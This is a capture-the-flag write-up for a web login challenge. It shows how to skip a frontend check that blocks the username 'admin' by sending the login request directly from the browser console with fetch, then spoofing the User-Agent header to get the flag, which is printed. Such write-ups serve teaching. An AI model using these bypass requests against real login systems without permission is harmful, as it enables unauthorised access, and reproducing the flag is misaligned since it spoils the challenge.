# Surfing on the Interwaves - 2 (ARSTOTZKA Strikes Again)

This challenge tests our knowledge of **HTTP Requests** as well as **responses**, requiring us to manually send request to a website's server bypassing frontend security.

**Author** - criticic

**Points** - 150

### Files provided:
- [https://secret-web-app.vercel.app/](https://secret-web-app.vercel.app/) Link to a login website.

### Analysing the files

Firstly the challenge statement contains what seems like a lot of information but on reading all of it, there isn't much we can make out of it. So we directly head to the provided website.

On opening the link, we can see a User-Interface which looks like a sort of login page asking for a '**Username**' and a '**Password**' to login. But this information is already provided to us on the same page in a note.

So we enter this information right away and click on the 'Access Archive' button. But this shows a message saying - 

> ALERT! IMPERIALIST SPY DETECTED! Username "admin" is strictly > forbidden by order of Arstotzka's Ministry of Information!

This suggests that the site is blocking us because we are entering the username as '**admin**'. So we must inspect the source of the webpage.

On entering Developer Tools/Inspect Element, we cannot see the elements directly in the index page since it is a REACT based webpage. So we head to the Debugger section and check the JS files that define the website.

Here we find the particular JS file - `app > page-aa55ccb6ce9c7c92.js` which deals with the requests sent to the server.

In this code we can see that before sending the actual request, the script checks if the username is 'admin' or a variation of it and immediately returns if the condition is met:

```javascript
h = async r => {
    if (
      r.preventDefault(),
      u(!0),
      i(''),
      c(''),
      'admin' === e.toLowerCase()
    ) {
      i(
        'ALERT! IMPERIALIST SPY DETECTED! Username "admin" is strictly forbidden by order of Arstotzka\'s Ministry of Information!'
      ),
      u(!1);
      return
    }
    try {
      let r = await fetch(
        '/api/auth/login',
        {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            username: e,
            password: t
          })
        }
      ),
      s = await r.json();
      r.ok ? (c(s.message), s.redirect && x.push(s.redirect)) : i(s.message)
    } catch (e) {
      i('SYSTEM ERROR! Please try again, comrade.')
    }
    u(!1)
}
```

This prevents the page from sending the request to the server in the first place if it finds out that the user has entered the username 'admin'. This is a classic example of ***Frontend Security***, which is a very weak form of security since it can be bypassed easily.

Here, what we do is send the appropriate request directly from the browser's console without having to interact with the page at all.

We can figure out the format of the request directly from the code and then paste it in the console replacing the values of the 'username' and 'password' fields with the data provided on the page:

```js
fetch(
    '/api/auth/login',
    {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({
            username: "admin",
            password: "GloryToArstotzka1982"
        })
    }
)
```

This request returns a `403 status code` which is a code for ***unauthorised access***. To know what caused this problem we check the response for the request where we find this message:

```js
{"message":"UNAUTHORIZED BROWSER DETECTED! Only the Arstotzkan-approved browser is allowed! Hint: Check user-agent comrade!"}
```

The server has responded that the it did not see the browser it was expecting and hence flagged the request as 'unauthorised'. This means that we must also modify the `headers` of the request and define the 'user-agent' to tell the server that we are using the browser that it expects which is '**EAST_GREETER**' as is mentioned on the page.This gives us the following request:

<a id="request"></a>
```js
fetch(
    '/api/auth/login',
    {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'User-Agent': 'EAST_GREETER'
        },
        body: JSON.stringify({
            username: "admin",
            password: "GloryToArstotzka1982"
        })
    }
)
```

On sending this request through the console, the server returns a `200 status code` which means '**OK**'. This means that the server has accepted our request and processed it. So we check the response this time and find the message containing the flag:

```js
{"message":"GLORY TO ARSTOTZKA! Flag: FLAG{4ll_h41l_4rst0tzk4}","success":true}
```


## Solution Walkthrough

**Step One** - Open the provided link in browser.

**Step Two** - Open you browser Inspect Element Tool/Developer Tools.

**Step Three** - Enter the given [request](#request) in the browser console and press enter.

**Step Four** - Check the response tab to find the flag.

### Final flag : 
`FLAG{4ll_h41l_4rst0tzk4}`

## Key Concepts

- Using browsers' Inspect element to view a webpage's source.
- Understanding **HTTP requests** and **responses**.